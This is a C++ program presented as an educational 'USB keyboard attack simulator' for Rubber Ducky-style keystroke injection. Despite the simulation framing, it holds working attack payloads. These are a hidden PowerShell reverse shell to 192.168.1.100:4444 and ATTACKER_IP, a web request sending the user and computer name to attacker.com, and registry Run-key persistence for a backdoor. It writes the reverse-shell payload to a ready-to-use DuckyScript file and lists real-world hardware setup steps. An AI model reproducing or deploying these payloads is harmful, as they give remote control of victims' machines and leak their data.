#include <iostream>
#include <string>
#include <vector>
#include <fstream>
#include <sstream>
#include <thread>
#include <chrono>
#include <cstdlib>
#include <ctime>

using namespace std;

// Color codes
#define RED     "\033[31m"
#define GREEN   "\033[32m"
#define YELLOW  "\033[33m"
#define BLUE    "\033[34m"
#define CYAN    "\033[36m"
#define MAGENTA "\033[35m"
#define RESET   "\033[0m"

class USBKeyboardSimulator {
private:
    vector<string> attack_log;
    time_t start_time;
    
public:
    USBKeyboardSimulator() {
        start_time = time(0);
        srand(time(0));
    }
    
    void printBanner() {
        cout << RED << R"(
╔═══════════════════════════════════════════════════════════╗
║         USB KEYBOARD ATTACK SIMULATOR v3.0                ║
║         Educational Tool - Simulation Mode Only           ║
╚═══════════════════════════════════════════════════════════╝
)" << RESET << endl;
        cout << CYAN << "Running in PRoot Container - Pure Simulation" << RESET << "\n\n";
    }
    
    void logEvent(const string& event) {
        attack_log.push_back(event);
        cout << YELLOW << "[LOG] " << event << RESET << endl;
    }
    
    void simulateDelay(int ms) {
        cout << BLUE << "[WAIT] " << ms << "ms delay simulated" << RESET << endl;
        // Simulate delay without actually sleeping (adjustable for demo)
        if (ms > 1000) {
            this_thread::sleep_for(chrono::milliseconds(100)); // Short sleep for demo
        }
    }
    
    void simulateTyping(const string& text, int speed = 50) {
        cout << GREEN << "[TYPING] " << text << RESET << endl;
        logEvent("Typed: " + text);
        
        // Animated typing effect
        cout << MAGENTA << "  ";
        for (char c : text) {
            cout << c << flush;
            this_thread::sleep_for(chrono::milliseconds(speed));
        }
        cout << RESET << endl;
    }
    
    void simulateKeyPress(const string& key, const string& mod = "") {
        string event = "Key press: ";
        if (!mod.empty()) {
            event = mod + "+" + key;
        } else {
            event = key;
        }
        
        cout << CYAN << "[KEY] " << event << RESET << endl;
        logEvent("Pressed: " + event);
    }
    
    void executeDuckyScript(const vector<string>& script) {
        cout << YELLOW << "\n=== EXECUTING DUCKYSCRIPT SIMULATION ===" << RESET << endl;
        
        for (const auto& line : script) {
            if (line.find("DELAY ") == 0) {
                int delay_ms = stoi(line.substr(6));
                simulateDelay(delay_ms);
            }
            else if (line.find("STRING ") == 0) {
                string text = line.substr(7);
                simulateTyping(text);
            }
            else if (line == "ENTER") {
                simulateKeyPress("ENTER");
            }
            else if (line == "TAB") {
                simulateKeyPress("TAB");
            }
            else if (line.find("GUI ") == 0) {
                string key = line.substr(4);
                simulateKeyPress(key, "WIN");
            }
            else if (line.find("CTRL-") == 0) {
                string key = line.substr(5);
                simulateKeyPress(key, "CTRL");
            }
            else if (line.find("ALT-") == 0) {
                string key = line.substr(4);
                simulateKeyPress(key, "ALT");
            }
            else if (line.find("SHIFT-") == 0) {
                string key = line.substr(6);
                simulateKeyPress(key, "SHIFT");
            }
        }
    }
    
    void demoReverseShell() {
        cout << RED << "\n=== REVERSE SHELL ATTACK SIMULATION ===" << RESET << endl;
        
        vector<string> attack = {
            "DELAY 2000",
            "GUI r",
            "DELAY 500",
            "STRING cmd",
            "ENTER",
            "DELAY 1000",
            "STRING powershell -NoP -NonI -W Hidden -Exec Bypass \"$client = New-Object System.Net.Sockets.TCPClient('192.168.1.100',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
            "ENTER"
        };
        
        executeDuckyScript(attack);
        logEvent("Reverse shell attack simulated to 192.168.1.100:4444");
    }
    
    void demoCredentialHarvesting() {
        cout << RED << "\n=== CREDENTIAL HARVESTING SIMULATION ===" << RESET << endl;
        
        vector<string> attack = {
            "DELAY 3000",
            "GUI r",
            "DELAY 500",
            "STRING powershell",
            "ENTER",
            "DELAY 1000",
            "STRING $url = 'http://attacker.com/steal.php'; $data = @{username=$env:USERNAME; computer=$env:COMPUTERNAME}; Invoke-WebRequest -Uri $url -Method POST -Body $data",
            "ENTER",
            "DELAY 500",
            "STRING exit",
            "ENTER"
        };
        
        executeDuckyScript(attack);
        logEvent("Credential harvesting attack simulated");
    }
    
    void demoPersistence() {
        cout << RED << "\n=== PERSISTENCE ATTACK SIMULATION ===" << RESET << endl;
        
        vector<string> attack = {
            "DELAY 2000",
            "GUI r",
            "DELAY 500",
            "STRING regedit",
            "ENTER",
            "DELAY 1000",
            "TAB",
            "TAB",
            "STRING HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "ENTER",
            "DELAY 500",
            "STRING Backdoor",
            "TAB",
            "STRING C:\\Windows\\System32\\backdoor.exe",
            "ENTER"
        };
        
        executeDuckyScript(attack);
        logEvent("Persistence mechanism simulated in registry");
    }
    
    void generatePayloadFile() {
        cout << CYAN << "\n=== GENERATING PAYLOAD FILES ===" << RESET << endl;
        
        // Generate DuckyScript payload
        ofstream ducky("payload_ducky.txt");
        if (ducky.is_open()) {
            ducky << R"(// USB Rubber Ducky Payload - Reverse Shell
DELAY 3000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden
ENTER
DELAY 1000
STRING $client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
ENTER
DELAY 500
STRING exit
ENTER)";
            ducky.close();
            logEvent("Generated: payload_ducky.txt");
        }
        
        // Generate Python payload
        ofstream python("payload_python.py");
        if (python.is_open()) {
            python << R"(#!/usr/bin/env python3
# USB Rubber Ducky Payload Generator

import time
import sys

class PayloadGenerator:
    def __init__(self):
        self.commands = []
        
    def add_delay(self, ms):
        self.commands.append(f"DELAY {ms}")
        
    def add_string(self, text):
        self.commands.append(f"STRING {text}")
        
    def add_enter(self):
        self.commands.append("ENTER")
        
    def add_gui(self, key):
        self.commands.append(f"GUI {key}")
        
    def generate(self, filename):
        with open(filename, 'w') as f:
            f.write("// Generated USB Ducky Payload\n")
            for cmd in self.commands:
                f.write(cmd + "\n")
        print(f"Payload saved to {filename}")

# Example: Create a reverse shell payload
gen = PayloadGenerator()
gen.add_delay(2000)
gen.add_gui("r")
gen.add_delay(500)
gen.add_string("cmd")
gen.add_enter()
gen.add_delay(1000)
gen.add_string("echo Attack Successful!")
gen.add_enter()

gen.generate("generated_payload.txt")
print("Payload generation complete!")";
            python.close();
            logEvent("Generated: payload_python.py");
        }
        
        // Generate bash script for Linux
        ofstream bash("payload_bash.sh");
        if (bash.is_open()) {
            bash << R"(#!/bin/bash
# Linux USB Ducky Payload Simulation
echo "Simulating USB Ducky attack on Linux..."

# Simulate keyboard input
simulate_keypress() {
    echo "[KEY] $1"
    sleep 0.2
}

simulate_type() {
    echo "[TYPING] $1"
    sleep $(echo "$1" | wc -c | awk '{print $1 * 0.05}')
}

# Attack sequence
echo "Starting attack simulation..."
sleep 2
simulate_keypress "CTRL+ALT+T"
sleep 1
simulate_type "whoami"
simulate_keypress "ENTER"
sleep 0.5
simulate_type "echo 'USB Ducky Attack Successful'"
simulate_keypress "ENTER"

echo "Attack simulation complete!")";
            bash.close();
            logEvent("Generated: payload_bash.sh");
            
            // Make it executable
            system("chmod +x payload_bash.sh 2>/dev/null");
        }
        
        cout << GREEN << "[+] Generated 3 payload files in current directory" << RESET << endl;
    }
    
    void showAttackLog() {
        cout << YELLOW << "\n=== ATTACK LOG ===" << RESET << endl;
        for (size_t i = 0; i < attack_log.size(); i++) {
            cout << i+1 << ". " << attack_log[i] << endl;
        }
    }
    
    void showRealWorldSetup() {
        cout << MAGENTA << "\n=== REAL-WORLD SETUP INSTRUCTIONS ===" << RESET << endl;
        cout << "\nFor REAL USB HID attacks (not simulation):\n" << endl;
        cout << "1. " << CYAN << "Arduino Leonardo/Micro:" << RESET << endl;
        cout << "   - Install Arduino IDE" << endl;
        cout << "   - Use Keyboard.h library" << endl;
        cout << "   - Program with DuckyScript payloads" << endl;
        
        cout << "\n2. " << CYAN << "Raspberry Pi Zero:" << RESET << endl;
        cout << "   - Flash Kali Linux or Raspberry Pi OS" << endl;
        cout << "   - Install 'git clone https://github.com/hak5darren/USB-Rubber-Ducky'" << endl;
        cout << "   - Use USB gadget mode" << endl;
        
        cout << "\n3. " << CYAN << "Android with USB OTG:" << RESET << endl;
        cout << "   - Rooted Android device" << endl;
        cout << "   - USB OTG cable" << endl;
        cout << "   - App: 'USB Keyboard' or 'HID Keyboard'" << endl;
        
        cout << "\n4. " << CYAN << "Commercial Tools:" << RESET << endl;
        cout << "   - Hak5 USB Rubber Ducky" << endl;
        cout << "   - Flipper Zero" << endl;
        cout << "   - Bash Bunny" << endl;
    }
    
    void interactiveMode() {
        cout << CYAN << "\n=== INTERACTIVE PAYLOAD BUILDER ===" << RESET << endl;
        
        vector<string> custom_script;
        string command;
        
        cout << "Build your own DuckyScript payload:" << endl;
        cout << "Commands: DELAY, STRING, ENTER, TAB, GUI, CTRL-, ALT-, SHIFT-, DONE" << endl;
        
        while (true) {
            cout << "\nCommand> ";
            getline(cin, command);
            
            if (command == "DONE") break;
            if (command == "HELP") {
                cout << "DELAY 1000 - Wait 1000ms" << endl;
                cout << "STRING text - Type 'text'" << endl;
                cout << "ENTER - Press Enter key" << endl;
                cout << "GUI r - Windows key + r" << endl;
                cout << "CTRL-c - Ctrl + c" << endl;
                continue;
            }
            
            custom_script.push_back(command);
            cout << GREEN << "[+] Added: " << command << RESET << endl;
        }
        
        if (!custom_script.empty()) {
            cout << YELLOW << "\n=== EXECUTING CUSTOM PAYLOAD ===" << RESET << endl;
            executeDuckyScript(custom_script);
        }
    }
    
    void displayMenu() {
        cout << "\n" << CYAN << "=== USB KEYBOARD ATTACK SIMULATOR ===" << RESET << endl;
        cout << "1. Run Reverse Shell Attack Simulation" << endl;
        cout << "2. Run Credential Harvesting Simulation" << endl;
        cout << "3. Run Persistence Attack Simulation" << endl;
        cout << "4. Interactive Payload Builder" << endl;
        cout << "5. Generate Payload Files" << endl;
        cout << "6. Show Attack Log" << endl;
        cout << "7. Real-World Setup Instructions" << endl;
        cout << "8. Quick Test (Hello World)" << endl;
        cout << "0. Exit" << endl;
        cout << "Choose option: ";
    }
    
    void run() {
        printBanner();
        
        cout << YELLOW << "Running in PRoot container - Simulation Mode Only" << RESET << endl;
        cout << "All attacks are simulated for educational purposes.\n" << endl;
        
        int choice;
        while (true) {
            displayMenu();
            cin >> choice;
            cin.ignore();
            
            switch(choice) {
                case 1:
                    demoReverseShell();
                    break;
                case 2:
                    demoCredentialHarvesting();
                    break;
                case 3:
                    demoPersistence();
                    break;
                case 4:
                    interactiveMode();
                    break;
                case 5:
                    generatePayloadFile();
                    break;
                case 6:
                    showAttackLog();
                    break;
                case 7:
                    showRealWorldSetup();
                    break;
                case 8:
                    simulateTyping("echo 'Hello from USB Ducky Simulator'");
                    simulateKeyPress("ENTER");
                    break;
                case 0:
                    cout << RED << "\nExiting simulator..." << RESET << endl;
                    cout << GREEN << "Attack log saved in memory (" << attack_log.size() << " events)" << RESET << endl;
                    return;
                default:
                    cout << RED << "Invalid choice!" << RESET << endl;
            }
            
            cout << "\nPress Enter to continue...";
            cin.ignore();
        }
    }
};

int main() {
    cout << RED << "================================================" << RESET << endl;
    cout << YELLOW << "    EDUCATIONAL SIMULATION TOOL ONLY" << RESET << endl;
    cout << "This is a simulation running in PRoot container.\n";
    cout << "Real USB HID attacks require physical hardware access.\n";
    cout << RED << "================================================" << RESET << endl;
    
    USBKeyboardSimulator simulator;
    simulator.run();
    
    return 0;
}
